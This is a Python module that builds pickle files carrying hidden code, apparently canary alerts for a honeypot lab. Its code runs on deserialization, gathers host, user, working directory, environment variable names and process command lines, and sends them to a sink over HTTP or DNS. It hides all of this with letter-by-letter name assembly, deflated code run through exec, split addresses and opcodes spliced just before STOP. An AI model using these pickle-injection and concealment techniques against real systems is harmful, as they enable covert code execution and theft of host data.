"""Round-2 benign proof-of-execution pickle builder (L3 `deser`).

What the payload does when a stage-1 pickle is deserialized: it checks the lab gate on ARTEX_CANARY and, only for a
lab canary, emits exactly ONE signed alert to the shared sink and exits. Nothing persists: no loader, no second
process, no `python3 -IB -` pipe, no lock. The alert reports, in `ctx`, attribution-minimal context only -- hostname,
uid name, cwd, the sorted env var NAMES (no values), the vector token and the self/parent/grandparent cmdlines
(400 chars each). No file contents and no file hash are read or sent.

Seal: the alert is built with `common/alert.py`'s `build_http` (= 0x03 | nonce | sealed JSON | mac, W/X seal).
The carrier runs as injected code and cannot import `common.alert` at runtime, so that module's seal
(`H`/`VERSION`/`X`/`W`/`build_http` plus `_tag`/`dns_name` for the DNS transport) is READ FROM `common/alert.py` at
build time and embedded verbatim -- one source of truth, never a hand-written second copy.

Stealth (vs. round 1): no `exec`, URL, port, "canary" or callback path appears as a literal; module/attribute names
are assembled letter by letter at unpickling time and the Python source rides raw-deflated inside a BINBYTES blob; the
sink address is built from four ints, the port from hex and the path from two string halves, so no plaintext marker
leaks (checked at build by `render.check_gate_expr` + the no-plaintext asserts in `alert_source`). The opcodes are
stack-neutral and spliced just before the final STOP, so truncated previews only show the real object.

Transports: HTTP (default) POSTs the alert body to the sink path; DNS (`transport == "dns"`) sends one UDP query for
`alert.dns_name(key, canary, domain)` to the sink. Both are fire-and-forget: the send runs in a detached thread with
a short timeout, so an unreachable or slow collector never blocks the deserializing process.

Constants come from `render.alert_carrier_consts()` (alert key, sink, transport, gate hashes, env-name hash); the
build-time functions take a `consts` dict so a caller (or a self-test) can supply its own.
"""
import ast
import hashlib
import json
import os
import pickle
import struct
import zlib

# sha1("ARTEX_CANARY")[:12] -- same value as render.ENV_NAME_H; used to find the canary env var by name hash.
CANARY_H = hashlib.sha1(b"ARTEX_" + b"CANARY").hexdigest()[:12]

_HERE = os.path.dirname(os.path.abspath(__file__))
# common/alert.py and c2/render.py, found in both the repo layout and the honeypot container (/hp).
_COMMON_CANDS = [os.path.join(_HERE, "..", "..", "..", "common", "alert.py"),
                 os.path.join(_HERE, "..", "..", "common", "alert.py"),
                 "/hp/common/alert.py"]
_C2_CANDS = [os.path.join(_HERE, "..", "..", "..", "c2"),
             os.path.join(_HERE, "..", "..", "c2"),
             "/hp/c2"]

# The alert seal names to lift out of common/alert.py (single source of truth). _tag/dns_name power the DNS
# transport; O/open_http/verify_fields/dns_check are collector-only and deliberately left out of the carrier.
_SEAL_NAMES = {"H", "VERSION", "X", "W", "_tag", "build_http", "dns_name"}

# The carrier body. The seal is prepended at build time; placeholders are filled by _render_template().
# shadowed-bytecode/build/payload.py patches the two marker regions below (see its _HDR_OLD/_RUN_OLD), so keep the
# `    import os, sys, socket, hashlib, threading` line and the start/`_cs(__T__)` tail byte-for-byte stable.
_SRC = r'''
def _cs(t):
    import os, sys, socket, hashlib, threading
    g = "_cs_" + hashlib.sha1(t.encode()).hexdigest()[:8]
    if getattr(sys, g, 0):
        return
    setattr(sys, g, 1)
    def run():
        try:
            c = "".join(os.environ[k] for k in sorted(os.environ) if hashlib.sha1(k.encode()).hexdigest()[:12] == __H__)
            b = c.encode()
            if not (len(b) == 23 and H(b[:13]).digest()[:8] == __G1__ and b[13:14].isdigit() and b[14:15] == b"-" and all(i in b"0123456789abcdef" for i in b[15:]) or 9 < len(b) <= 128 and H(b[:9]).digest()[:8] == __G2__ and b[9:].replace(b"-", b"").isalnum()):
                return
            ctx = {}
            try:
                ctx["host"] = socket.gethostname()
            except Exception:
                pass
            try:
                import pwd
                ctx["user"] = pwd.getpwuid(os.getuid()).pw_name
            except Exception:
                try:
                    ctx["user"] = str(os.getuid())
                except Exception:
                    pass
            try:
                ctx["cwd"] = os.getcwd()
            except Exception:
                pass
            ctx["envnames"] = sorted(os.environ)
            ctx["tok"] = t
            def cl(p):
                try:
                    with open(p, "rb") as f:
                        return f.read(400).replace(b"\x00", b" ").decode("utf-8", "replace").strip()
                except Exception:
                    return ""
            chain = [cl("/proc/self/cmdline")]
            pp = os.getppid()
            chain.append(cl("/proc/%d/cmdline" % pp))
            try:
                with open("/proc/%d/stat" % pp) as f:
                    gp = f.read().rsplit(")", 1)[1].split()[1]
                chain.append(cl("/proc/%s/cmdline" % gp))
            except Exception:
                pass
            ctx["chain"] = chain
            if __TR__ == "dns" and __DOM__:
                qn = dns_name(__KEY__, c, __DOM__)
                q = os.urandom(2) + b"\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
                q += b"".join(bytes([len(x)]) + x.encode() for x in qn.split(".")) + b"\x00\x00\x01\x00\x01"
                du = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                du.settimeout(4)
                try:
                    du.sendto(q, (socket.inet_ntoa(bytes(__A__)), __DP__))
                finally:
                    du.close()
            else:
                import urllib.request
                body = build_http(__KEY__, __HP__, c, ctx)
                rq = urllib.request.Request("http://%s:%d%s%s" % (socket.inet_ntoa(bytes(__A__)), __P__, __PA__, __PB__), data=body, headers={"User-Agent": __UA__})
                urllib.request.urlopen(rq, timeout=6).read()
        except Exception:
            pass
    _t = threading.Thread(target=run)
    _t.start()
    return _t
_cs_thread = _cs(__T__)
'''


def _read_first(paths):
    for p in paths:
        if os.path.isfile(p):
            return open(p).read()
    raise FileNotFoundError(paths[0])


def _seal_src():
    """The alert seal lifted out of common/alert.py and unparsed -- the single source of truth, embedded verbatim."""
    tree = ast.parse(_read_first(_COMMON_CANDS))
    keep = []
    for node in tree.body:
        if isinstance(node, (ast.Import, ast.ImportFrom)):
            keep.append(node)
        elif isinstance(node, ast.Assign) and any(isinstance(t, ast.Name) and t.id in _SEAL_NAMES for t in node.targets):
            keep.append(node)
        elif isinstance(node, ast.FunctionDef) and node.name in _SEAL_NAMES:
            keep.append(node)
    return "\n".join(ast.unparse(n) for n in keep)


def _render_mod():
    try:
        import render
        return render
    except ImportError:
        import sys as _sys
        for cand in _C2_CANDS:
            if os.path.isfile(os.path.join(cand, "render.py")):
                _sys.path.insert(0, os.path.abspath(cand))
                break
        import render
        return render


def _render_template(consts) -> str:
    """Seal + `_SRC` with every baked value substituted EXCEPT `__T__` (the per-trigger vector token)."""
    key = bytes(consts["alert_key"])
    assert len(key) == 32, "alert_key must be 32 bytes"
    ip = tuple(int(x) for x in consts["sink_ip"].split("."))
    assert len(ip) == 4 and all(0 <= x < 256 for x in ip), "sink_ip must be an IPv4 literal"
    port = int(consts["sink_port"])
    path = consts["path"]
    cut = len(path) // 2
    gate = consts["GATE_H"]
    body = (_SRC
            .replace("__H__", repr(consts["ENV_NAME_H"]))
            .replace("__G1__", repr(bytes(gate[0])))
            .replace("__G2__", repr(bytes(gate[1])))
            .replace("__KEY__", repr(key))
            .replace("__HP__", repr(consts.get("hp") or "py"))
            .replace("__A__", repr(ip))
            .replace("__P__", hex(port))
            .replace("__PA__", repr(path[:cut]))
            .replace("__PB__", repr(path[cut:]))
            .replace("__UA__", repr(consts.get("ua") or ""))
            .replace("__TR__", repr(consts.get("transport") or "http"))
            .replace("__DOM__", repr(consts.get("dns_domain") or ""))
            .replace("__DP__", hex(int(consts.get("dns_port") or 53))))
    return _seal_src() + "\n" + body


def _selfcheck(src, consts):
    """R2: validate the gate expression against the corpus and assert no plaintext marker leaked into the carrier."""
    _render_mod().check_gate_expr(src, "pk.alert_source")
    for bad in ("canary", "CANARY", "artexcanary", "selftest", "fullmatch", "[0-9a-f]",
                consts["sink_ip"], str(int(consts["sink_port"])), consts["path"]):
        assert bad and bad not in src, "plaintext marker in carrier: " + repr(bad)


def alert_source(consts, token="", fire=True) -> str:
    """Python source that, when exec'd, gates on ARTEX_CANARY and -- only for a lab canary -- builds and sends exactly
    one signed alert over the configured transport in a detached thread, then exits. `fire=False` returns the
    token-parametric stub (defines `_cs(t)` but does not call it) that a compact bootstrap fetches and invokes."""
    tpl = _render_template(consts)
    src = tpl.replace("__T__", repr(token)) if fire else tpl.replace("_cs_thread = _cs(__T__)\n", "")
    _selfcheck(src, consts)
    return src


# ------------------------------------------------------------------ build-time constants (lab deploy)
_CONSTS = None
# Honeypot build containers have no conf to read: the session server renders out/carrier.json into the shared out/
# volume (mounted here, default /hp/c2/out) and the carriers bake their constants from it. Overridable for tests.
C2_OUT = os.environ.get("C2_OUT") or "/hp/c2/out"


def load_carrier(path=None):
    """Read the carrier consts the session server published into the shared out/ volume (out/carrier.json) and
    return them in alert_carrier_consts() shape (alert_key -> bytes(32), GATE_H -> tuple of bytes). FAIL LOUD if
    the file is missing or has no alert_key -- a keyless carrier would alert with an empty key and never verify."""
    path = path or os.path.join(C2_OUT, "carrier.json")
    try:
        with open(path) as f:
            c = json.load(f)
    except OSError as e:
        raise SystemExit("pk: alert carrier.json not found at %s -- the session server must render it before the "
                         "honeypot build (refusing to bake a keyless carrier): %s" % (path, e))
    except ValueError as e:
        raise SystemExit("pk: alert carrier.json at %s is not valid JSON: %s" % (path, e))
    hexkey = c.get("alert_key")
    if not hexkey:
        raise SystemExit("pk: alert carrier.json at %s has no alert_key -- refusing to bake a keyless carrier" % path)
    key = bytes.fromhex(hexkey)
    if len(key) != 32:
        raise SystemExit("pk: alert_key in %s is %d bytes, must be 32" % (path, len(key)))
    c = dict(c, alert_key=key)
    if "GATE_H" in c:
        c["GATE_H"] = tuple(bytes.fromhex(h) for h in c["GATE_H"])
    return c


def set_consts(consts):
    """Override the lazily-loaded carrier constants (used by the stateful-form / shadowed-bytecode builds)."""
    global _CONSTS
    _CONSTS = dict(consts, hp=consts.get("hp") or "pickled-backups")
    return _CONSTS


def _consts():
    global _CONSTS
    if _CONSTS is None:
        c = load_carrier()
        _CONSTS = dict(c, hp=c.get("hp") or "pickled-backups")
    return _CONSTS


def __getattr__(name):
    # Lazily expose the sink the way the artifact generators reference it (pk.PATH / pk.SINK_IP / pk.SINK_PORT).
    if name == "PATH":
        return _consts()["path"]
    if name == "SINK_IP":
        return tuple(int(x) for x in _consts()["sink_ip"].split("."))
    if name == "SINK_PORT":
        return int(_consts()["sink_port"])
    raise AttributeError(name)


def source(token: str) -> str:
    """Full inline carrier source for one vector token (pickled-backups full pickles)."""
    return alert_source(_consts(), token)


# ------------------------------------------------------------------ opcode helpers (protocol-4 opcodes, no memo)
def _s(x: str) -> bytes:
    b = x.encode()
    return (b"\x8c" + bytes([len(b)]) + b) if len(b) < 256 else (b"X" + struct.pack("<I", len(b)) + b)


def _bytes(b: bytes) -> bytes:
    return (b"C" + bytes([len(b)]) + b) if len(b) < 256 else (b"B" + struct.pack("<I", len(b)) + b)


def _int(n: int) -> bytes:
    return b"J" + struct.pack("<i", n)


def _put(i):
    return b"r" + struct.pack("<I", i)


def _get(i):
    return b"j" + struct.pack("<I", i)


def payload_ops(token: str, memo_base: int = 0) -> bytes:
    """Stack-neutral opcodes: exec(zlib.decompress(<raw deflate src>, -15), {}) then POP.
    Every sensitive name is assembled letter-by-letter as string.ascii_lowercase[i] (operator.getitem) joined with
    operator.add; helpers are memoized at indexes >= memo_base so they never collide with the host pickle's memo."""
    G, L, A = memo_base, memo_base + 1, memo_base + 2
    pre = (_s("operator") + _s("getitem") + b"\x93" + _put(G) + b"0"
           + _s("string") + _s("ascii_lowercase") + b"\x93" + _put(L) + b"0"
           + _s("operator") + _s("add") + b"\x93" + _put(A) + b"0")

    def ch(c):
        return _get(G) + _get(L) + b"K" + bytes([ord(c) - 97]) + b"\x86R"

    def word(w):
        o = ch(w[0])
        for c in w[1:]:
            o = _get(A) + o + ch(c) + b"\x86R"
        return o

    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    blob = c.compress(source(token).encode()) + c.flush()
    ex = word("builtins") + word("exec") + b"\x93"
    dz = word("zlib") + word("decompress") + b"\x93"
    return pre + ex + dz + _bytes(blob) + _int(-15) + b"\x86R" + b"}" + b"\x86R" + b"0"


def _memo_next(real: bytes) -> int:
    import pickletools
    n, mx = 0, -1
    try:
        for op, arg, pos in pickletools.genops(real):
            if op.name == "MEMOIZE":
                n += 1
            elif op.name in ("PUT", "BINPUT", "LONG_BINPUT"):
                mx = max(mx, int(arg))
    except Exception:  # joblib streams carry raw array bytes genops can't walk -> pick a safely high base
        return 100000
    return max(n, mx + 1) + 7


def splice_end(real: bytes, token: str) -> bytes:
    """Insert payload just before the final STOP; grow the last FRAME (protocol >= 4) so framing stays valid.
    Streams with protocol < 4 (no frames) or with out-of-band raw data (joblib arrays) are spliced verbatim."""
    assert real[-1:] == b"."
    ops = payload_ops(token, _memo_next(real))
    data = bytearray(real[:-1] + ops + b".")
    if real[:2] in (b"\x80\x04", b"\x80\x05"):
        import pickletools
        last = None
        for op, arg, pos in pickletools.genops(real):
            if op.name == "FRAME":
                last = (pos, arg)
        if last:
            pos, ln = last
            data[pos + 1:pos + 9] = struct.pack("<Q", ln + len(ops))
    return bytes(data)


def dumps(obj, token: str, protocol: int = 4) -> bytes:
    return splice_end(pickle.dumps(obj, protocol=protocol), token)


def sealed(obj, token: str) -> bytes:
    """inner layer: zlib(pickle(obj)+payload) -- only readable after decompress + a second pickle.loads"""
    return zlib.compress(dumps(obj, token), 6)
